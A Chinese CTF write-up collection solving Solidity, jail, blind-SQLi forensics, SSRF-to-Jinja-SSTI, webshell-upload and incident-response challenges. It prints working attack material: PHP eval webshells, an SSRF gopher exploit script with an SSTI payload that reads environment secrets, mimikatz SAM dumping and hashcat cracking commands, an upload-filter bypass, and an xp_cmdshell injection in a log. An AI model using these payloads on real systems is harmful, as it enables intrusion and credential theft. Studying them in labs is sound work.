直接调用合约的 `unlock(1825)` 函数来解锁，然后调用 `getFlag()` 获取 flag



**利用工具**:

- Remix IDE

- MetaMask 钱包

- Sepolia 测试网 ETH



### 4. 利用过程

[參考](https://blog.csdn.net/Maolei_NyaRu_/article/details/151724470)




## **步骤1**: 配置环境



### MetaMask 连接到 Sepolia 测试网

- 访问 `https://developer.metamask.io/` 在 `Infura RPC` 中 `Active Endpoints` 找到 `Ethereum Sepolia` 复制 `Ethereum Sepolia` 的 HTTPS 端点

- 在 MetaMask 中 点击 "Add network" 手动添加



```text

网络名称: Sepolia

RPC URL: Ethereum Sepolia 的 HTTPS 端点

链 ID: 11155111

货币符号: ETH

区块浏览器: https://sepolia.etherscan.io

```



### 获取 Sepolia [测试 ETH](https://cloud.google.com/application/web3/faucet/ethereum/sepolia)




##  **步骤2**: 与合约交互

打开 `Remix Desktop`



打开题目附件所在 `SimpleVault2.0_user.sol` 的文件夹 然后在上方点击三角形按钮



在 Remix 界面的最左侧，会看到一列垂直的图标：



点击那个看起来像右下角有个小火箭?(`反正是一个好像四边形的东西`)的图标或者鼠标悬停在图标上会显示 "Deploy & Run Transactions"



点击后，主界面会显示以下内容：

```text

ENVIRONMENT 下拉菜单

ACCOUNT

GAS LIMIT

VALUE

CONTRACT

At Address

```



在 ENVIRONMENT 下拉菜单中，选择 "`Borwser Wallet`"



会弹出一个网页连接请求，点击`Sepolia Testnet - MetaMask` "连接"



然后返回 `Remix Desktop`



"At Address" 输入题目地址 `0x88DC8f1de5Ff74d644C1a1defDc54869E5Ce3c08`



点击 "At Address"

打开下方在 `Deployed Contracts` 下方的  `SIMPLEVAULT AT 0X88D...E3C08`



在 `unlock` 输入 `1825` 然后点击`unlock`



然后再点击 `getFlag` 等待一会儿得到

```text

0:

string: flag{E4sy_S0lidity_D3v_F1a9_C0d3_4ud1t}

````




### 5. 获取Flag

```

flag{E4sy_S0lidity_D3v_F1a9_C0d3_4ud1t}

```

---



# [Misc] 应急响应-初识



## 题目信息

- **题目名称**: 应急响应-初识

- **目标系统**: Windows Server



## 解题步骤



### 1. 系统环境

- **网站目录**: 登录虚拟机 (`Administrator/Newst@r`) 后发现两个Web根目录

  - `C:\inetpub\wwwroot\`

  - `C:\ProgramData\phpstudy_pro\WWW\`



### 2. 初步排查

首先检查主要Web目录文件：

```bash

# 检查inetpub目录

C:\inetpub\wwwroot\index.php

C:\inetpub\wwwroot\upload.php

C:\inetpub\aspupload.exe



# 检查phpStudy目录  

C:\ProgramData\phpstudy_pro\WWW\index.php

C:\ProgramData\phpstudy_pro\WWW\upload.php

```



### 3. 深入调查

```bash

# 检查 Web 目录

cd "C:\ProgramData\phpstudy_pro\WWW"



# 检查 index.php 内容

Get-Content index.php -Raw



# 检查 upload.php 内容  

Get-Content upload.php -Raw



# 检查 uploads 目录

ls uploads -Force

```



在`C:\ProgramData\phpstudy_pro\WWW\uploads`目录中发现隐藏文件：

```bash

Mode                 LastWriteTime         Length Name

----                 -------------         ------ ----

-a----          2025/9/1     23:26         272226 20250901232659_68b5bb435c519.png

-a----          2025/9/1     23:29          62110 20250901232910_68b5bbc6e2056.png

-a----          2025/9/1     23:29          80537 20250901232954_68b5bbf2ad8c5.jpg

-a----          2025/9/1     23:30        5667133 20250901233010_68b5bc0219561.jpg

-a----          2025/9/1     23:30         149317 20250901233018_68b5bc0a6ab6a.png

-a----          2025/9/1     23:30          49504 20250901233042_68b5bc22c7ea4.jpg

-a-h--          2025/9/1     23:31            299 _________.php(隐藏文件)

```



### 4. 隐藏文件分析

发现的文件`_________.php`内容如下：

```php

<?php

@error_reporting(0);

function Decrypt($data)

{

    $key="e45e329feb5d925b"; //该密钥为连接密码32位md5值的前16位，默认连接密码rebeyond

    return openssl_decrypt(base64_decode($data), "AES-128-ECB", $key,OPENSSL_PKCS1_PADDING);

}

$post=Decrypt(file_get_contents("php://input"));

@eval($post);

?>

```



## 密码计算分析



### 1. 代码分析

```php

$key="e45e329feb5d925b"; //该密钥为连接密码32位md5值的前16位，默认连接密码rebeyond

```



**关键信息**：

- 密钥：`e45e329feb5d925b`

- 注释明确说明：**默认连接密码是 `rebeyond`**



## 影子用户查找



### 1. 发现影子用户

```powershell

Get-LocalUser

```

发现隐藏用户：**`nEw5tar$`**



### 2. 发现创建账号工具

在 `C:\Users` 目录发现：

- `CreateHiddenAccount_v0.2.exe` (WgpSec团队工具)

- 工具发布时间：通过[GitHub](https://github.com/wgpsec/CreateHiddenAccount/releases)查询确认发布时间为 **2022-01-18**



### 3. 提取影子用户密码

使用 mimikatz 提取用户哈希([參考](https://blog.csdn.net/qq_45927819/article/details/122731789))：

```bash

# 导出 SAM 和 SYSTEM

reg save HKLM\SAM C:\sam.save

reg save HKLM\SYSTEM C:\system.save



# 使用 mimikatz 分析

lsadump::sam /sam:C:\sam.save /system:C:\system.save

```

得到 `nEw5tar$` 用户的 NTLM 哈希：`7e5c358b43a26bddec105574bee24eef`



使用 hashcat 破解：

```bash

hashcat -m 1000 -a 3 hash.txt -1 ?l?u ?1?1?1?1?1?1?1 --force

```

成功破解出明文密码：**`Ns2025`**



### 4. 获取Flag

```

flag{rebeyond_2022-01-18_Ns2025}

```

---



# [Misc] NeuroJail



## 题目信息

- 题目名称: jail-Neuro jail

- 容器地址: `nc 8.147.132.32 27654`

- 题目类型: Python Jail（C++ 模板注入）



## 解题步骤



### 1. 环境与约束分析

题目服务端逻辑：

- 接受 Base64 输入，解码得到 `content`。

- 约束：长度 ≤ 200；黑名单字符：`()`、`[]`、`{}`、`<>`（任一出现即退出）。

- 将 `content` 替换进 C++ 模板 `/* YOUR CODE HERE */` 位置，编译并执行。

- 若运行输出中包含 `NewStar!!!`，则读取并打印 `./flag`。



模板（`template_cpp.cpp`）：

```cpp

#include <iostream>

#include <string>



int main() {

    /* YOUR CODE HERE */

    std::string s = "NoWay";

    std::cout << s;

    return 0;

}

```



目标很明确：不使用被禁字符，在 200 字以内，让最终输出包含 `NewStar!!!`。



### 2. 绕过思路（行拼接 + 行注释）

- 利用 C 预处理的“行拼接”规则：物理行末尾的反斜杠 `\` 会把下一行与本行拼接为同一行。

- 构造一行初始化我们自己的 `s`，并在末尾使用 `//` 注释 + 行末反斜杠，把模板中的下一行 `std::string s = "NoWay";` 整行吞掉（变成注释内容）。

- 效果：变量 `s` 被我们设为 `"NewStar!!!"`，后续 `std::cout << s;` 输出即为目标字符串。



payload：

```

std::string s="NewStar!!!"; //\

```

说明：该 payload 会被插入到 `/* YOUR CODE HERE */` 所在行，行末 `\` 与模板中下一行拼接，使得 `std::string s = "NoWay";` 成为注释的一部分而失效。



### 3. 交互与验证

- 将上述 payload Base64 编码后发送到远端交互，服务端会编译并执行。

- 实测输出：

```

Program output:

NewStar!!!

```

- 由于输出包含 `NewStar!!!`，服务端随即打印 flag。



### 4. 最终Flag

```

flag{5a1e57af-c744-4a51-b671-4226ae527637}

```

---



# [Misc] 看看你有多大



## 题目信息

- **题目名称**: 流量分析-听声辩位

- 目標：依 HTTP 回應大小判斷布林結果，還原盲注枚舉的資料與最終 flag

- 文件：

    - `blindsql.pcapng`（HTTP 封包）

    - `blindsql.log`（从`blindsql.pcapng`手动复制HTTP的资料出来）



## 解題思路

1. 先觀察 `blindsql.log` 的「回應長度 Length」分佈，發現兩個主要穩定值：1091 與 1124。

```log

No. Time    Source  Destination Protocol    Length  Info

4   0.000981    171.16.20.55    171.16.20.89    HTTP    264 GET /Mimikyu-main/sqli/Less-5/?id=1 HTTP/1.1

5   0.004781    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

13  0.050044    171.16.20.55    171.16.20.89    HTTP    528 GET /Mimikyu-main/sqli/Less-5/?id=1&VuTj=4838%20AND%201%3D1%20UNION%20ALL%20SELECT%201%2CNULL%2C%27%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E%27%2Ctable_name%20FROM%20information_schema.tables%20WHERE%202%3E1--%2F%2A%2A%2F%3B%20EXEC%20xp_cmdshell%28%27cat%20..%2F..%2F..%2Fetc%2Fpasswd%27%29%23 HTTP/1.1

17  0.063173    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

22  0.500164    171.16.20.55    171.16.20.89    HTTP    264 GET /Mimikyu-main/sqli/Less-5/?id=1 HTTP/1.1

26  0.513979    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

31  0.534252    171.16.20.55    171.16.20.89    HTTP    267 GET /Mimikyu-main/sqli/Less-5/?id=2403 HTTP/1.1

35  0.547576    171.16.20.89    171.16.20.55    HTTP    1124    HTTP/1.1 200 OK  (text/html)

40  0.560905    171.16.20.55    171.16.20.89    HTTP    282 GET /Mimikyu-main/sqli/Less-5/?id=1.%27....%29%22%28. HTTP/1.1

44  0.573751    171.16.20.89    171.16.20.55    HTTP    1289    HTTP/1.1 200 OK  (text/html)

49  0.589913    171.16.20.55    171.16.20.89    HTTP    291 GET /Mimikyu-main/sqli/Less-5/?id=1%27PAsPCJ%3C%27%22%3ErygoAq HTTP/1.1

53  0.602024    171.16.20.89    171.16.20.55    HTTP    1297    HTTP/1.1 200 OK  (text/html)

58  2.354146    171.16.20.55    171.16.20.89    HTTP    310 GET /Mimikyu-main/sqli/Less-5/?id=1%29%20AND%206968%3D6115%20AND%20%285352%3D5352 HTTP/1.1

62  2.366790    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

67  2.382380    171.16.20.55    171.16.20.89    HTTP    310 GET /Mimikyu-main/sqli/Less-5/?id=1%29%20AND%209470%3D9470%20AND%20%283705%3D3705 HTTP/1.1

71  2.395483    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

76  2.411671    171.16.20.55    171.16.20.89    HTTP    284 GET /Mimikyu-main/sqli/Less-5/?id=1%20AND%204136%3D2183 HTTP/1.1

80  2.424913    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

85  2.444428    171.16.20.55    171.16.20.89    HTTP    284 GET /Mimikyu-main/sqli/Less-5/?id=1%20AND%209470%3D9470 HTTP/1.1

89  2.456971    171.16.20.89    171.16.20.55    HTTP    1091    HTTP/1.1 200 OK  (text/html)

````

2. 透過植入的恆真/恆假測試（如 `AND 24=24` 與 `AND 24=85`）比對得出布林映射：

     - True → 回應長度 1091

     - False → 回應長度 1124

3. 將每個 Client 的 GET 請求與下一個 Server 的 `HTTP/1.1 200 OK` 配對，解析請求 URL 中的盲注探測式：

     - 形式：`ORD(MID((SELECT … LIMIT offset,1), pos, 1)) > threshold`（亦有 `= value` 的等號探測）

     - 依相同的 `(target, offset, pos)` 聚合多次探測，推回單一字元的 ASCII 值

4. 針對不同 target 還原：

     - Schemas（INFORMATION_SCHEMA.SCHEMATA）

     - `newstar2025` 的 Tables（INFORMATION_SCHEMA.TABLES）

     - `newstar2025.week4` 的 Columns（INFORMATION_SCHEMA.COLUMNS）

     - `newstar2025.week4` 的實際資料：`SELECT IFNULL(CAST(value AS NCHAR),0x20) FROM newstar2025.week4 ORDER BY id LIMIT n,1`



## 腳本：

```py

import re

import os

import sys

from urllib.parse import unquote

from collections import defaultdict, Counter



LOG_PATH = os.path.join(os.path.dirname(__file__), 'blindsql.log')




def read_log_pairs(path: str):

    """

    讀取 log，回傳 (req_info_decoded, resp_len) 的串列。

    演算法：逐行掃描，遇到 Client GET 記錄後，尋找其後第一個 Server->Client 且包含 "HTTP/1.1 200 OK" 的記錄，採其 Length。

    """

    pairs = []

    pending = None  # (line_no, decoded_get)



    with open(path, encoding='utf-8', errors='ignore') as f:

        for raw in f:

            raw = raw.rstrip('\n')

            if not raw or not re.match(r'^\d+\t', raw):

                continue

            parts = raw.split('\t')

            if len(parts) < 7:

                continue

            try:

                no = int(parts[0])

            except Exception:

                continue

            src = parts[2].strip()

            dst = parts[3].strip()

            proto = parts[4].strip()

            info = parts[6].strip()

            # 拿 Length 欄位，必要時轉 int

            try:

                length = int(parts[5].strip())

            except Exception:

                length = None



            if proto == 'HTTP' and 'GET ' in info and src.endswith('.55') and dst.endswith('.89'):

                # 只收對目標主機的 GET；解碼 URL 便於 regex

                # 只萃取 "GET ... HTTP/1.1" 中間的路徑查詢

                m = re.search(r'GET\s+([^ ]+)\s+HTTP/1\.1', info)

                if not m:

                    continue

                path_q = m.group(1)

                decoded = unquote(path_q)

                pending = (no, decoded)

                continue



            if pending and proto == 'HTTP' and src.endswith('.89') and dst.endswith('.55') and 'HTTP/1.1 200 OK' in info and length is not None:

                # 配對成功

                pairs.append((pending[1], length))

                pending = None



    return pairs




def learn_bool_mapping(pairs):

    """

    根據已知恆真/恆假測試，學習回應長度對應布林值。

    - 找到包含 " AND 24=24 " 的請求，視為 True

    - 找到包含 " AND 24=85 " 的請求，視為 False

    若學不到，回退常見對應：1091->True, 1124->False

    回傳: true_len, false_len

    """

    t_counter = Counter()

    f_counter = Counter()

    for req, L in pairs:

        if ' AND 24=24 ' in req:

            t_counter[L] += 1

        if ' AND 24=85 ' in req:

            f_counter[L] += 1

    true_len = 1091

    false_len = 1124

    if t_counter:

        true_len = t_counter.most_common(1)[0][0]

    if f_counter:

        false_len = f_counter.most_common(1)[0][0]

    return true_len, false_len




def collect_ord_tests(pairs, true_len, false_len):

    """

    解析 ORD(MID((SELECT ...), pos,1)) 的 '>' 與 '=' 測試。

    回傳: tests[(key, off, pos)] -> list[('gt', th, is_true) | ('eq', val)]

    """

    tests = defaultdict(list)

    # 大於與等於兩種樣式

    gt_re = re.compile(r"ORD\(MID\(\((SELECT\s+.+?)\)\s*,\s*(\d+)\s*,\s*1\)\)>(\d+)", re.IGNORECASE)

    eq_re = re.compile(r"ORD\(MID\(\((SELECT\s+.+?)\)\s*,\s*(\d+)\s*,\s*1\)\)=(\d+)", re.IGNORECASE)

    limit_re = re.compile(r"LIMIT\s+(\d+)\s*,\s*1", re.IGNORECASE)



    for req, L in pairs:

        for regex, kind in ((gt_re, 'gt'), (eq_re, 'eq')):

            m = regex.search(req)

            if not m:

                continue

            sel = m.group(1)

            pos = int(m.group(2))

            val = int(m.group(3))

            off = None

            mo = limit_re.search(sel)

            if mo:

                off = int(mo.group(1))

            key = re.sub(r"\s+", " ", sel.strip())

            if kind == 'gt':

                tests[(key, off, pos)].append(('gt', val, L == true_len))

            else:

                tests[(key, off, pos)].append(('eq', val))



    return tests




def infer_char(obs):

    """

    根據觀測推斷單一字元。優先使用等號 (=val)。否則用 '>' 界定區間。

    """

    if not obs:

        return '?'

    eqs = [v for k, v, *rest in ((o[0], o[1], *o[2:]) for o in obs) if k == 'eq']

    if eqs:

        c = eqs[0]

        return chr(c) if 0 <= c <= 255 else '?'

    lows = [v for k, v, b in obs if k == 'gt' and b]

    highs = [v for k, v, b in obs if k == 'gt' and not b]

    lower = max(lows) if lows else None

    upper = min(highs) if highs else None

    if lower is not None and upper is not None:

        c = upper if upper - lower <= 1 else lower + 1

    elif lower is not None:

        c = lower + 1

    elif upper is not None:

        c = upper

    else:

        return '?'

    c = max(32, min(126, c))

    return chr(c)




def reconstruct_strings(tests):

    """

    把觀測轉成每目標 key、offset 的字串。

    """

    pos_map_all = defaultdict(lambda: defaultdict(dict))  # key -> off -> {pos: char}

    for (key, off, pos), obs in tests.items():

        ch = infer_char(obs)

        pos_map_all[key][off][pos] = ch



    recon = defaultdict(dict)  # key -> off -> str

    for key, by_off in pos_map_all.items():

        for off, pos_map in by_off.items():

            if not pos_map:

                continue

            max_pos = max(pos_map)

            s = ''.join(pos_map.get(i, '?') for i in range(1, max_pos + 1))

            recon[key][off] = s

    return recon




def pick_outputs(recon):

    """

    從重建結果挑選關鍵輸出，並做最小整理/去重。

    """

    schemata = []

    tables = []

    columns = []

    values = {}



    schema_hex = '6e65777374617232303235'  # 'newstar2025'

    for key, by_off in recon.items():

        ukey = key.upper()

        # SCHEMATA

        if 'FROM INFORMATION_SCHEMA.SCHEMATA' in ukey:

            for off, s in by_off.items():

                if off is None:

                    continue

                schemata.append((off, s.strip()))

        # TABLES (only newstar2025)

        elif 'FROM INFORMATION_SCHEMA.TABLES' in ukey and f'TABLE_SCHEMA=0X{schema_hex.upper()}' in ukey:

            for off, s in by_off.items():

                if off is None:

                    continue

                tables.append((off, s.strip()))

        # COLUMNS (week4)

        elif 'FROM INFORMATION_SCHEMA.COLUMNS' in ukey and 'TABLE_NAME=0X7765656B34' in ukey and f'TABLE_SCHEMA=0X{schema_hex.upper()}' in ukey:

            for off, s in by_off.items():

                if off is None:

                    continue

                columns.append((off, s.strip()))

        # VALUES (week4)

        elif ' FROM NEWSTAR2025.WEEK4 ' in ukey:

            for off, s in by_off.items():

                # 對同 offset 取最長字串以去重/補齊

                if off is None:

                    continue

                cur = values.get(off)

                if cur is None or len(s) > len(cur):

                    values[off] = s.strip()



    schemata.sort()

    tables.sort()

    columns.sort()

    value_rows = sorted(values.items())

    return schemata, tables, columns, value_rows




def main():

    path = LOG_PATH

    if not os.path.isfile(path):

        print('blindsql.log 不存在，請放在本腳本同資料夾。')

        sys.exit(1)



    print('[*] 讀取與配對請求/回應...')

    pairs = read_log_pairs(path)

    print(f'[*] 總配對數: {len(pairs)}')



    print('[*] 學習回應長度對應布林值...')

    t_len, f_len = learn_bool_mapping(pairs)

    print(f'    True -> Length {t_len}, False -> Length {f_len}')



    print('[*] 擷取 ORD(MID(...)) 測試...')

    tests = collect_ord_tests(pairs, t_len, f_len)

    print(f'    測試點數: {len(tests)}')



    print('[*] 重建與匯總...')

    recon = reconstruct_strings(tests)

    schemata, tables, columns, value_rows = pick_outputs(recon)



    lines = []

    lines.append('=== SCHEMATA ===')

    for off, s in schemata:

        lines.append(f'[{off}] {s}')

    lines.append('')



    lines.append('=== TABLES OF newstar2025 ===')

    for off, s in tables:

        lines.append(f'[{off}] {s}')

    lines.append('')



    lines.append('=== COLUMNS (newstar2025.week4) ===')

    for off, s in columns:

        lines.append(f'[{off}] {s}')

    lines.append('')



    lines.append('=== NEWSTAR2025.WEEK4 VALUE ===')

    for off, s in value_rows:

        lines.append(f'[{off}] {s}')

    lines.append('')



    out_path = os.path.join(os.path.dirname(__file__), 'reconstruct_out.txt')

    with open(out_path, 'w', encoding='utf-8') as f:

        f.write('\n'.join(lines))



    print('[*] NEWSTAR2025.WEEK4 value (by id asc):')

    for off, s in value_rows:

        print(f'  - [{off}] {s}')

    print(f'[*] 已輸出: {out_path}')




if __name__ == '__main__':

    main()

```



## 結果

```bin

[*] 讀取與配對請求/回應...

[*] 總配對數: 963

[*] 學習回應長度對應布林值...

    True -> Length 1091, False -> Length 1124

[*] 擷取 ORD(MID(...)) 測試...

    測試點數: 169

[*] 重建與匯總...

[*] NEWSTAR2025.WEEK4 value (by id asc):

  - [0] flag{blind_injection_Re@lly_Biggg!}

```



## 最終 Flag

```

flag{blind_injection_Re@lly_Biggg!}

```



# Web 题目



# [Web] ssti在哪里？



## 题目信息

- **题目名称**: ssti在哪里？

- **访问方式**: http://8.147.132.32:23823/



## 技术分析（服务链路）

1. 前端为 PHP 页面 `index.php`，接受 POST 字段 `url` 并用 curl 拉取该 URL

2. 容器内运行两个 Flask：

    - `app.py`：接收 `name`，转发 form POST 到 `http://localhost:5001/`；

    - `internal_web.py`（127.0.0.1:5001）：`render_template_string(template)` 渲染 POST `template` 字段。

3. 组合成 SSRF（PHP curl/gopher）→ 内部 HTTP（127.0.0.1:5000）→ Jinja SSTI 的利用链。



## 利用思路与关键点

- 通过 `url` 触发 curl 的 gopher:// 请求，向 `127.0.0.1:5000` 发送原始 HTTP：`name=<Jinja 模板>`。

- `app.py` 收到后把 `name` 当 `template` 转发给 `internal_web.py`，直接被 `render_template_string` 渲染。

- 在模板上下文中可取到 `config/request/g` 等对象，通过 `__globals__` 访问 `os` 并读取环境变量（镜像内设置了 `ICQ_FLAG`）。



### 关键 payload

读取环境变量：



```

{{ (config.__class__.__init__.__globals__.get('os') or globals().get('os')).environ.get('ICQ_FLAG','') }}

```



说明：优先走 `config.__class__.__init__.__globals__`，失败再回退到 `globals()`，并用 `.get` 避免 KeyError 触发 500。



## 构造 raw HTTP + gopher

将下述原始请求整体 URL 编码后，拼到 `gopher://127.0.0.1:5000/_<encoded>`，作为 `url` 提交给前端：



POST / HTTP/1.1\r\n

Host: 127.0.0.1:5000\r\n

Content-Type: application/x-www-form-urlencoded\r\n

Content-Length: <len>\r\n

\r\n

name=<jinja payload>



## 脚本

Python 自动脚本

```py

import sys

from urllib.parse import quote

import requests



DEFAULT_HOST = '8.147.132.32'

DEFAULT_PORT = 23823



TEMPLATE_PAYLOAD = "{{ (config.__class__.__init__.__globals__.get('os') or globals().get('os')).environ.get('ICQ_FLAG','') }}"




def build_gopher(payload: str) -> str:

    body = f'name={payload}'

    raw = f"POST / HTTP/1.1\r\nHost: 127.0.0.1:5000\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body.encode('utf-8'))}\r\n\r\n" + body

    return 'gopher://127.0.0.1:5000/_' + quote(raw, safe='')




def main(argv):

    host = argv[1] if len(argv) > 1 else DEFAULT_HOST

    port = int(argv[2]) if len(argv) > 2 else DEFAULT_PORT

    payload = argv[3] if len(argv) > 3 else TEMPLATE_PAYLOAD



    url = f'http://{host}:{port}/'

    g = build_gopher(payload)

    print('[*] POSTing to', url)

    print('[*] gopher preview:', g[:200] + '...')

    try:

        r = requests.post(url, data={'url': g}, timeout=15)

        print({'url': g})

    except Exception as e:

        print('[!] error:', e)




if __name__ == '__main__':

    main(sys.argv)

```



成功获取flag：

```

flag{c98d678c-ac8d-4620-b5cb-22b02f82d765}

```

---



# [Web] 武功秘籍



## 题目信息

- **题目名称**: 武功秘籍

- **访问方式**: https://eci-2zee2enr78t0ajkl90d6.cloudeci1.ichunqiu.com:80



## 题面理解与线索

- 题目强调了「CVE（公共漏洞与暴露）」。打开网站，发现网站系统为「稻草人企业站管理系统」。

- 公开文章提示其后台存在弱口令与上传校验可绕过，能在后台通过图片上传点上载一句话木马并在文件管理中找到可执行的 PHP 文件。




## 解题步骤

参考：`https://blog.csdn.net/qq_53079406/article/details/127238674`



### 1) 后台登录（弱口令）

1. 访问后台登录页（可按参考文章给出的后台路径或从页面线索推断）。

2. 题面给出的账号密码不可用，尝试弱口令 `admin/admin`，成功登录后台。

    - 若失败，可按通用方法进行弱口令爆破（详见前面week WP，此处略）。



### 2) 添加新闻并上传一句话 WebShell（前端拦截）

1. 后台依流程：先添加「新闻类目」，再「添加新闻」。

2. 在新闻的缩略图上传处准备一句话木马 `webshell.php`：

```php

<?php @eval($_POST['flag']); ?>

```

3. 直接上传会提示不允许，说明存在扩展名/MIME 限制。



### 3) 抓包改 Content-Type 绕过上传限制

抓包工具安装参考：`https://blog.csdn.net/qq_33204709/article/details/145829712`

1. 使用抓包工具（Burp Suite）拦截上传请求。

2. 将该文件部件的 `Content-Type` 修改为 `image/jpeg`，保持文件名仍为 `webshell.php`。

3. 转发请求后即可成功上传。



### 4) 在文件管理中定位上传文件

1. 进入：系统管理 → 文件管理 → `uploads/news`。

2. 在按日期划分的目录中找到刚才上传的文件，记录访问 URL，例如：

```

https://eci-2zee2enr78t0ajkl90d6.cloudeci1.ichunqiu.com//uploads/news/2025_10_17/2510171110424590.php

```



### 5) 用中国蚁剑连接 WebShell 拿 Flag

1. 打开中国蚁剑，新建：

    - 类型：PHP

    - URL：填写上一步的文件 URL

    - 密码：`flag`（对应木马中 `$_POST['flag']`）

2. 连接成功后在站点根目录找到 `flag` 文件，在根目录即可得到本题 flag。



成功获取flag：

```

flag{c2180556-9da2-4840-aa76-4aaeeece357b}

```

---

# Week 5


# [Misc] 应急响应-把你mikumiku掉-3



## 题目信息

- 题目名称：应急响应-把你mikumiku掉-3

- 题目内容：被加密文件里面的内容是什么？



## 解题过程



### 1. 系统初步排查



首先登入 `sudo -i` root避免一些权限不足问题



然后查看根目录结构：

```bash

ls -la /

```



**关键输出**：

```

total 3968944

drwxr-xr-x  23 root  root        4096 Oct 20 05:03 .

drwxr-xr-x  23 root  root        4096 Oct 20 05:03 ..

lrwxrwxrwx   1 root  root           7 Apr 22  2024 bin -> usr/bin

drwxr-xr-x   2 root  root        4096 Feb 26  2024 bin.usr-is-merged

drwxr-xr-x   4 root  root        4096 Oct 16 20:24 boot

dr-xr-xr-x   2 root  root        4096 Aug 27  2024 cdrom

drwxr-xr-x  20 root  root        3960 Oct 20 04:43 dev

drwxr-xr-x 118 root  root        4096 Oct 20 04:43 etc

drwxr-xr-x   3 root  root        4096 Oct 17 05:27 home

lrwxrwxrwx   1 root  root           7 Apr 22  2024 lib -> usr/lib

lrwxrwxrwx   1 root  root           9 Apr 22  2024 lib64 -> usr/lib64

drwx------   2 root  root       16384 Oct 16 20:10 lost+found

drwxr-xr-x   2 root  root        4096 Aug 27  2024 media

-rwxr-xr-x   1 mikuu mikuu      16456 Oct 17 14:09 mikumikumiku

drwxr-xr-x   2 root  root        4096 Aug 27  2024 mnt

drwxr-xr-x   3 root  root        4096 Oct 16 20:31 opt

dr-xr-xr-x 333 root  root           0 Oct 20 04:43 proc

drwx------   5 root  root        4096 Oct 20 04:44 root

drwxr-xr-x  23 root  root         700 Oct 20 04:43 run

lrwxrwxrwx   1 root  root           8 Apr 22  2024 sbin -> usr/sbin

drwxr-xr-x   2 root  root        4096 Apr  3  2024 sbin.usr-is-merged

drwxr-xr-x   2 root  root        4096 Oct 16 20:17 snap

drwxr-xr-x   2 root  root        4096 Aug 27  2024 srv

-rw-------   1 root  root  4955891968 Oct 16 20:12 swap.img

dr-xr-xr-x  13 root  root           0 Oct 20 04:43 sys

drwxrwxrwt   9 root  root        4096 Oct 20 10:46 tmp

drwxr-xr-x  14 root  root        4096 Oct 17 05:41 usr

drwxr-xr-x  13 root  root        4096 Oct 20 04:43 var

```



**关键发现**：

- `mikumikumiku` 文件

- `file /mikumikumiku`，是ELF可执行文件



直接运行程序：



```bash

/mikumikumiku

```

输出：



```text

+++++++++ IY++ RES++ ...

+++++++++ flag.txt

```

分析：程序期望读取当前目录下的 flag.txt 文件作为输入。




### 2. 在系统中搜索可疑文件：



```bash

# 查找与flag相关的文件

find / -name "*flag*" | head -30

```



发现关键文件：

```text

/home/mikuu/flag.miku

```

### 3. 分析加密文件



查看加密文件内容：

```bash

cat /home/mikuu/flag.miku

```

输出为乱码，确认是加密后的二进制文件。



### 5. 运行加密工具获取参数



```bash

cp /home/mikuu/flag.miku ./flag.txt

/mikumikumiku

```



**关键输出**：

```

++++++++ IV++ AES+ + ...

++++++++++++ flag.enc

++++++++ 123456789ABCDEF01122334455667788

++++ IV+ 19198101145140EFFEDCBA9876543210

```



### 6. 解密过程



```bash

# 使用OpenSSL解密

openssl aes-128-cbc -d -in /home/mikuu/flag.miku -out decrypted.txt -K 123456789ABCDEF01122334455667788 -iv 19198101145140EFFEDCBA9876543210



# 查看解密结果

cat decrypted.txt

```



**成功输出**：`flag{Miku_miku_oo_ee_oo}`



最终答案：

```

flag{Miku_miku_oo_ee_oo}

```

---



# [应急响应] 应急响应-把你mikumiku掉-1



## 题目信息

- 题目名称：应急响应-把你mikumiku掉-1

- 题目内容：城邦为世界第一公主殿下搭建了网站，突然受到了CVE组织的攻击，你能帮城邦对服务器进行排查吗

- 账号：newstar 密码：newstar

- 目标：找到攻击者使用的漏洞编号



## 解题过程



### 1. 系统初步排查



首先登录系统：

```bash

newstar login: newstar

Password: newstar

sudo -i #登入root

newstar

```



**思考过程**：题目提到网站被攻击，需要先找到Web服务相关文件和日志。



检查根目录结构：

```bash

ls -la /

```



**关键发现**：

- `/mikumikumiku` 文件（可能是后门）

- `/opt/tomcat` 目录（存在Web服务）



### 2. Web服务排查



检查Tomcat目录：

```bash

ls -la /opt/tomcat/

ls -la /opt/tomcat/REELASE-NOTES | grep -i 'version'

```



**发现**：Tomcat 9.0.98版本，`webapps/ROOT`目录下存在可疑文件`miku.jsp`



检查webshell文件：

```bash

cat /opt/tomcat/webapps/ROOT/miku.jsp

```



**发现**：这是一个JSP内存马，用于持久化控制。



### 3. 日志分析排查



查看Tomcat访问日志：

```bash

ls -la /opt/tomcat/logs/

cat /opt/tomcat/logs/localhost_access_log.2025-10-17.txt | grep "miku.jsp"

```



**关键发现**：

```

192.168.100.1 - [17/Oct/2025:04:53:07 +0000] "PUT /xxxxx/session HTTP/1.1" 409 653

192.168.100.1 - [17/Oct/2025:04:53:19 +0000] "GET /miku.jsp HTTP/1.1" 500 2244

```



**思考过程**：攻击者通过`PUT /xxxxx/session`请求创建了`miku.jsp`文件，这明显是Session反序列化攻击的特征。



### 4. 配置检查



检查Tomcat配置：

```bash

grep -A1 -B1 "readonly" /opt/tomcat/conf/web.xml

```



**输出**：

```xml

<param-name>readonly</param-name>

<param-value>false</param-value>

```



**发现**：`readonly`设置为`false`，允许PUT方法上传文件。




**试错过程**：

1. 首先尝试 `CVE-2017-12615` - Tomcat PUT方法任意文件上传（答案错误）

2. 尝试 `CVE-2017-12617` - CVE-2017-12615的绕过（答案错误）  

3. 尝试 `CVE-2020-9484` - Tomcat Session反序列化（答案错误）

4. 尝试 `CVE-2020-35492` - Tomcat 9.x PUT方法上传（答案错误）



**最终发现**：通过搜寻引擎搜寻关键讯息`cve Apache Tomcat Session 反序列化 RCE`，发现这是[**CVE-2025-24813**](https://www.cnblogs.com/smileleooo/p/18772389)



### 6. 漏洞原理分析



根据CVE描述，这是一个Tomcat RCE漏洞：

- **影响版本**：Tomcat 9.0.0-M1 至 9.0.98

- **利用条件**：

  - `readonly=false`

  - 启用部分PUT请求支持

  - 使用基于文件的会话持久化

- **攻击方式**：通过不完整的PUT请求将恶意序列化数据写入会话文件，触发反序列化执行任意代码



